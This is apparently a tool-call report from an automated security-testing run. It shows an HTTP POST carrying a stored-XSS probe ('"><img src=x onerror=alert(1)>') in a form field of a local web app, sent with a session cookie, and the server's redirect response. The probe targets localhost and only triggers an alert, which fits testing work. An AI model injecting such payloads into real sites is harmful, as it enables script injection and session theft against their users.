# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-5
- **Identifier**: xss_img_payload_retest_cookie
- **Call ID**: 3KuqbpCcoqoK6XJrwc1l4DFHHHE

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYgLw.lRcDLZcYQImt-tf_0pY9yS_ADGQ'
https: auto
method: POST
post-params: name="><img src=x onerror=alert(1)>&email=xss2@test.com&amount=2
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:5003/add_transaction
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/add_transaction)
[info] request packet (564 bytes):
POST /add_transaction HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYgLw.lRcDLZcYQImt-tf_0pY9yS_ADGQ
Content-Type: application/x-www-form-urlencoded
Content-Length: 82

name=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E&email=xss2%40test.com&amount=2
[info] remote 127.0.0.1:5003 is open
[info] dns: 109ns, connect: 291.586µs, server: 23.813103ms, total: 35.208429ms
[info] response: HTTP/1.1 302 FOUND (body size: 213)
[info] response packet [size:429] saved to /home/djx/yakit-projects/temp/http-response-1330986207.txt
[info] response packet (429 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.0.6 Python/3.8.17
Date: Tue, 15 Dec 2026 13:51:15 GMT
Content-Type: text/html; charset=utf-8
Location: /transactions
Vary: Cookie
Connection: close
Content-Length: 213

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/transactions">/transactions</a>. If not, click the link.

``````````

## STDERR

(empty)
